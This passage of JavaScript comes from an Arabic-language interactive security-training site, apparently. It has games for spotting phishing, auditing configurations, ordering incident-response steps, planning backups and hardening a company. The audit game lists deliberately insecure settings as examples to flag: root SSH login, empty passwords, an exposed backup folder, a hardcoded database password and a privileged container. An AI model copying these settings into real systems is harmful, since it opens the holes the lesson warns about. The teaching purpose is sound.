 function load(){var m=MAILS[i];found={};fl.innerHTML="";fb.textContent="";mail.innerHTML='<div class="mh"><span data-f="from">من: '+esc(m.from)+'</span><b>'+m.subj+'</b></div><div class="mb">'+m.body+'</div><p class="cap">'+(i+1)+'/'+MAILS.length+' · مرّر الفأرة فوق الروابط لترى وجهتها</p>';
  mail.querySelectorAll("[data-f]").forEach(function(s){s.style.cursor="pointer";s.onclick=function(){var k=s.dataset.f,t=m.flags[k];if(!t){fb.textContent="لا شيء مريب هنا.";return;}if(!found[k]){found[k]=1;s.classList.add("flagged");U.el("li",null,"🚩 "+t,fl);}};});}
 function judge(p){var m=MAILS[i],n=Object.keys(found).length,need=(m.need||Object.keys(m.flags)).length;
  if(p!==m.phish){fb.textContent="✗ "+(m.phish?"هذه رسالة تصيّد. ابحث عن العلامات.":"هذه رسالة سليمة: مرسل داخلي معروف، بلا روابط ولا طلبات ولا استعجال.");fb.style.color="var(--bad)";return;}
  if(m.phish&&n<need){fb.textContent="الحكم صحيح، لكن وجدت "+n+" علامة فقط من "+need+". اضغط على كل ما يريبك.";fb.style.color="var(--warn)";return;}
  score++;fb.textContent="✓ ممتاز!";fb.style.color="var(--ok)";U.emit("phish",{score:score});setTimeout(function(){i++;if(i<MAILS.length)load();else{mail.innerHTML="<p>🎉 أنهيت الرسائل الثلاث. القاعدة الذهبية: لا تضغط ولا تحوّل، بل تحقق من قناة أخرى.</p>";}},1500);}
 bp.onclick=function(){judge(true);};bs.onclick=function(){judge(false);};load();U.emit("phish",{score:0});};

/* ================= config audit ================= */
var AUD={
 ssh:{lb:"sshd_config",t:"/etc/ssh/sshd_config",lines:["Port 22","PermitRootLogin yes","PasswordAuthentication yes","PubkeyAuthentication yes","PermitEmptyPasswords yes","X11Forwarding no","MaxAuthTries 3","AllowUsers samer reem"],bad:{1:"دخول root مباشرة: اجعلها no، وادخل بحسابك ثم sudo.",2:"كلمات السر تُخمَّن: اعتمد المفاتيح واجعلها no.",4:"حساب بلا كلمة سر يدخل! no دائماً."}},
 nginx:{lb:"nginx",t:"/etc/nginx/sites-enabled/site",lines:["server {","  listen 80;","  server_name company.sy;","  root /var/www/html;","  autoindex on;","  location /backup/ { allow all; }","  server_tokens on;","  location ~ /\\.git { deny all; }","}"],bad:{1:"لا HTTPS: أضف listen 443 ssl وحوّل 80 إليه.",4:"يعرض قائمة كل الملفات لأي زائر.",5:"مجلد النسخ الاحتياطية مكشوف للعالم!",6:"يكشف رقم إصدار nginx للمهاجمين: off."}},
 compose:{lb:"docker-compose",t:"docker-compose.yml",lines:["services:","  db:","    image: mysql:latest","    environment:","      MYSQL_ROOT_PASSWORD: 123456","    ports:","      - \"0.0.0.0:3306:3306\"","  app:","    image: company/app:1.4.2","    privileged: true","    restart: unless-stopped"],bad:{2:"latest: الإصدار يتغير فجأة ويكسر النظام. ثبّت رقماً.",4:"كلمة سر ضعيفة ومكتوبة صراحة: استخدم ملف .env أو secrets.",6:"قاعدة البيانات مفتوحة على كل الشبكات: اربطها 127.0.0.1 أو لا تنشر المنفذ.",9:"privileged يعطي الحاوية صلاحيات المضيف كاملة."}},
 router:{lb:"الراوتر",t:"إعدادات الراوتر",lines:["اسم المستخدم: admin","كلمة السر: admin","الإدارة عن بعد من WAN: مفعّلة","WPS: مفعّل","تشفير الواي فاي: WPA2/WPA3","شبكة الضيوف: معزولة","البرنامج الثابت: 2019 (بلا تحديث)","UPnP: مفعّل"],bad:{1:"كلمة السر الافتراضية: أول ما يجربه أي أحد.",2:"لوحة التحكم مكشوفة على الإنترنت.",3:"WPS قابل للكسر بالتخمين.",6:"برنامج قديم بثغرات معروفة.",7:"UPnP يسمح لأي جهاز داخلي بفتح منافذ للخارج."}},
 git:{lb:"GitHub",t:"مستودع المشروع العام على GitHub",lines:["README.md","src/app.js",".env   (DB_PASS=Sup3r!, API_KEY=sk_live_9f...)","config/prod.json   (\"jwt_secret\": \"changeme\")","package.json",".gitignore   (node_modules)","backup.sql   (نسخة كاملة من قاعدة البيانات)"],bad:{2:"أسرار في المستودع العام: غيّرها فوراً (الحذف لا يكفي، تبقى في التاريخ).",3:"سر JWT افتراضي: أي أحد يزوّر رموز دخول.",6:"قاعدة البيانات كاملة منشورة للعالم!"}},
 mysql:{lb:"MySQL",t:"صلاحيات قاعدة البيانات",lines:["CREATE USER 'app'@'%' IDENTIFIED BY 'app';","GRANT ALL PRIVILEGES ON *.* TO 'app'@'%';","CREATE USER 'report'@'192.168.1.%' IDENTIFIED BY 'R3p!x9#kQ';","GRANT SELECT ON company.sales TO 'report'@'192.168.1.%';","-- لا يوجد نسخ احتياطي مجدول"],bad:{0:"'%' يعني من أي مكان، وكلمة السر = اسم المستخدم.",1:"كل الصلاحيات على كل القواعد: التطبيق يحتاج قاعدته فقط.",4:"بلا نسخ احتياطي: خطأ واحد أو فدية = خسارة كل شيء."}}};
L.audit=function(el){U.lab(el,"🛡 غرفة التدقيق الأمني: اضغط على كل سطر خطير");var keys=Object.keys(AUD),cur=keys[0],done={},miss=0;
 var seg=U.seg(el,keys.map(function(k){return [k,AUD[k].lb];}),cur,function(v){cur=v;load();},"case");var hdr=U.el("div","note",null,el),box=U.el("div","code auditbox",null,el),fl=U.el("ul",null,null,el);
 function load(){var a=AUD[cur],f=done[cur]=done[cur]||{};var nb=Object.keys(a.bad).length;hdr.innerHTML="<b dir=\"ltr\">"+a.t+"</b> — وجدت "+Object.keys(f).length+" من "+nb;box.innerHTML="";fl.innerHTML="";
  a.lines.forEach(function(l,i){var d=U.el("div","aline"+(f[i]?" bad":""),esc(l),box);d.onclick=function(){if(a.bad[i]){if(!f[i]){f[i]=1;d.classList.add("bad");load();if(Object.keys(f).length===nb){U.event("secaudit",cur);}emit();}}else{miss++;d.classList.add("fine");setTimeout(function(){d.classList.remove("fine");},600);emit();}};});
  Object.keys(f).forEach(function(i){U.el("li",null,"🚩 <code dir=\"ltr\">"+esc(a.lines[i])+"</code> — "+a.bad[i],fl);});}
 function emit(){var full=keys.filter(function(k){return done[k]&&Object.keys(done[k]).length===Object.keys(AUD[k].bad).length;}).length;U.emit("audit",{full:full,miss:miss});}
 load();emit();};

/* ================= incident response ================= */
var IR=[["التحضير","خطة مكتوبة، أرقام التواصل، نسخ احتياطية مجربة، وسجلات مفعّلة قبل أي حادثة."],["الاكتشاف والتحليل","ما الذي حدث؟ متى؟ ما الأجهزة المصابة؟ من السجلات والتنبيهات."],["الاحتواء","افصل الجهاز المصاب عن الشبكة (لا تطفئه: الذاكرة فيها أدلة)، وغيّر كلمات السر."],["الاستئصال","احذف البرمجيات الخبيثة، أغلق الثغرة التي دخل منها المهاجم."],["التعافي","أعد الأنظمة من نسخ نظيفة، وراقبها عن قرب أياماً."],["الدروس المستفادة","اجتماع بلا لوم: ماذا نغيّر كي لا تتكرر؟ حدّث الخطة."]];
L.ir=function(el){U.lab(el,"رتّب مراحل الاستجابة للحادثة");var order=IR.map(function(x,i){return i;}).sort(function(){return Math.random()-.5;});var list=U.el("div","irlist",null,el),fb=U.el("div","note",null,el),st={};
 function draw(){list.innerHTML="";order.forEach(function(k,pos){var r=U.el("div","irrow",'<span class="n">'+(pos+1)+'</span><b>'+IR[k][0]+'</b><small>'+IR[k][1]+'</small>',list);var up=U.el("button",null,"↑",r),dn=U.el("button",null,"↓",r);up.type=dn.type="button";up.onclick=function(){if(pos>0){order[pos]=order[pos-1];order[pos-1]=k;draw();}};dn.onclick=function(){if(pos<order.length-1){order[pos]=order[pos+1];order[pos+1]=k;draw();}};});
  var ok=order.every(function(k,i){return k===i;});fb.textContent=ok?"✓ الترتيب صحيح! هذا إطار NIST الذي تعتمده أغلب الفرق.":"رتّب بالأسهم حتى يصبح الترتيب منطقياً.";fb.style.color=ok?"var(--ok)":"";if(ok)st.order=1;U.emit("ir",st);}
 draw();
 U.el("h4",null,"سيناريو: الساعة 9 صباحاً، ملفات المحاسبة صارت بامتداد .locked ورسالة فدية على الشاشة. ما أول ما تفعله؟",el);
 var ch=[["أطفئ كل الأجهزة فوراً","bad","الإطفاء يمسح الذاكرة وأدلتها. افصل الشبكة بدل الإطفاء."],["افصل الجهاز المصاب عن الشبكة وأبلغ المسؤول","ok","✓ صحيح: احتواء الانتشار أولاً، مع الحفاظ على الأدلة."],["ادفع الفدية بسرعة لاستعادة الملفات","bad","لا ضمان لاسترجاع الملفات، وتموّل المهاجم. اعتمد على النسخ الاحتياطية."],["أعد التشغيل وجرّب برنامج حماية مجاني","bad","قد تشفّر الفدية ما تبقى عند الإقلاع. احتوِ أولاً."]];
 var cs=U.el("div","seg",null,el),cf=U.el("div","note",null,el);ch.forEach(function(c){var b=U.el("button",null,c[0],cs);b.type="button";b.onclick=function(){cf.textContent=c[2];cf.style.color=c[1]==="ok"?"var(--ok)":"var(--bad)";if(c[1]==="ok"){st.first=1;U.emit("ir",st);}};});};

/* ================= backup 3-2-1 ================= */
L.backup=function(el){U.lab(el,"خطة النسخ الاحتياطي: هل تنجو بياناتك؟");
 var c=U.checks(el,[{id:"copies",label:"3 نسخ على الأقل من البيانات المهمة"},{id:"media",label:"على نوعين مختلفين من الوسائط (قرص + NAS/شريط)"},{id:"off",label:"نسخة خارج المبنى أو في السحابة"},{id:"imm",label:"نسخة غير قابلة للتعديل أو مفصولة (offline)"},{id:"test",label:"تجربة استعادة فعلية كل شهر"},{id:"auto",label:"النسخ يعمل تلقائياً ويُبلغ عند الفشل"}],run);
 var out=U.el("div",null,null,el),st={};
 var DIS=[["💥 قرص الخادم تعطّل",function(v){return v.copies;}],["🔥 حريق في غرفة الخوادم",function(v){return v.off;}],["🦠 فدية تشفّر كل ما على الشبكة",function(v){return v.imm||v.off&&v.copies;}],["🤦 موظف حذف مجلداً قبل أسبوع",function(v){return v.copies&&v.auto;}],["😱 اكتشفنا أن النسخ فاسدة منذ شهور",function(v){return v.test&&v.auto;}]];
 function run(){var v={};["copies","media","off","imm","test","auto"].forEach(function(k){v[k]=c.v(k);});var ok=0;
  out.innerHTML='<table class="t"><tr><th>الكارثة</th><th>النتيجة</th></tr>'+DIS.map(function(d){var s=d[1](v);if(s)ok++;return '<tr class="'+(s?"jm":"jl")+'"><td>'+d[0]+'</td><td>'+(s?"✓ استعدنا البيانات":"✗ خسرنا البيانات")+'</td></tr>';}).join("")+'</table><p class="note">نجوت من '+ok+' / '+DIS.length+'</p>';st.ok=ok;U.emit("backup",st);}
 run();};

/* ================= capstone: harden the company ================= */
var CTRL=[["mfa","تحقق ثنائي MFA لكل الحسابات",3],["patch","تحديثات تلقائية للأنظمة والراوترات",3],["pwd","مدير كلمات سر وسياسة 14+ حرفاً",2],["fw","جدار ناري بسياسة «امنع ما لم يُسمح»",3],["seg","فصل الشبكات VLAN: الكاميرات والضيوف والخوادم",2],["edr","برنامج حماية ومراقبة على الأجهزة",2],["backup","نسخ احتياطي 3-2-1 مُجرَّب",3],["train","تدريب الموظفين على التصيّد",2],["logs","تجميع السجلات وتنبيهات",2],["least","أقل صلاحيات: لا أحد مدير بلا حاجة",2],["vpn","الدخول من الخارج عبر VPN فقط",2],["ssh","SSH بالمفاتيح فقط، و fail2ban",2]];
var ATK=[["تصيّد يسرق كلمة سر مدير",["mfa","train"]],["تخمين كلمات سر SSH",["ssh","fw"]],["ثغرة قديمة في الراوتر",["patch","vpn"]],["فدية من مرفق بريد",["backup","edr","train"]],["كاميرا مخترقة تصل للخوادم",["seg","fw"]],["موظف ساخط ينسخ قاعدة البيانات",["least","logs"]],["كلمة سر مسرّبة من موقع آخر",["mfa","pwd"]],["دخول المهاجم دون أن يلاحظ أحد لأسابيع",["logs","edr"]]];
L.secscore=function(el){U.lab(el,"مشروع التخرج: حصّن الشركة بميزانية محدودة");var budget=14;U.el("p","cap","لكل إجراء كلفة (نقاط). الميزانية "+budget+" نقطة. اختر بحكمة، ثم شاهد أي الهجمات تصدّها.",el);
 var on={},list=U.el("div","ctrllist",null,el),info=U.el("div","note",null,el),out=U.el("div",null,null,el);
 CTRL.forEach(function(c){var b=U.el("button","ctrl",'<b>'+c[1]+'</b><small>كلفة '+c[2]+'</small>',list);b.type="button";b.onclick=function(){var used=spent();if(!on[c[0]]&&used+c[2]>budget){info.textContent="تجاوزت الميزانية! أزل إجراءً آخر.";info.style.color="var(--bad)";return;}on[c[0]]=!on[c[0]];b.classList.toggle("on",!!on[c[0]]);run();};});
 function spent(){return CTRL.reduce(function(s,c){return s+(on[c[0]]?c[2]:0);},0);}
 function run(){var used=spent(),blocked=0;info.textContent="المصروف: "+used+" / "+budget;info.style.color="";
  out.innerHTML='<table class="t"><tr><th>الهجوم</th><th>النتيجة</th></tr>'+ATK.map(function(a){var s=a[1].some(function(k){return on[k];});if(s)blocked++;return '<tr class="'+(s?"jm":"jl")+'"><td>'+a[0]+'</td><td>'+(s?"🛡 صُدّ":"💥 نجح")+'</td></tr>';}).join("")+'</table><p class="note">صددت '+blocked+' / '+ATK.length+(blocked===ATK.length?" 🏆 دفاع متكامل! لاحظ: لا يوجد إجراء واحد سحري، بل طبقات.":"")+'</p>';
  U.emit("secscore",{blocked:blocked,used:used});}
 run();};
})();
